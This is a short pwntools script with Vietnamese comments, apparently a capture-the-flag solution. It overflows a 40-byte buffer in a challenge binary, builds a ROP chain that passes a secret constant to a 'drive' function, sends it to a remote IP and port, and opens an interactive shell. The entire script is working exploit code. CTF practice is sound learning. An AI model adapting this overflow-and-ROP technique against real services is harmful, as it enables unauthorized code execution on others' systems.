from pwn import *

# Thiết lập môi trường
context.binary = elf = ELF('./chall')
# p = process('./chall') # Chạy local
p = remote('143.198.163.4', 15858) # Chạy trên server thật

# 1. Tìm địa chỉ hàm drive
drive_addr = elf.symbols['drive']

# 2. Tìm gadget pop rdi; ret
# Thông thường trong các file không stripped, gadget này nằm ở __libc_csu_init
rop = ROP(elf)
pop_rdi = rop.find_gadget(['pop rdi', 'ret'])[0]
ret_gadget = rop.find_gadget(['ret'])[0] # Dùng để căn chỉnh stack 16-byte (nếu cần)

# 3. Chuẩn bị tham số
secret_key = 0x48435344

# 4. Dựng payload
# Offset là 40 bytes
payload = b"A" * 40 
payload += p64(pop_rdi)
payload += p64(secret_key)
# Thêm một lệnh ret để tránh lỗi crash do lệch stack (MOVAPS) trên Ubuntu mới
payload += p64(ret_gadget) 
payload += p64(drive_addr)

# Gửi payload
p.sendlineafter(b"Canary Court\n", payload)

# Tương tác với shell
p.interactive()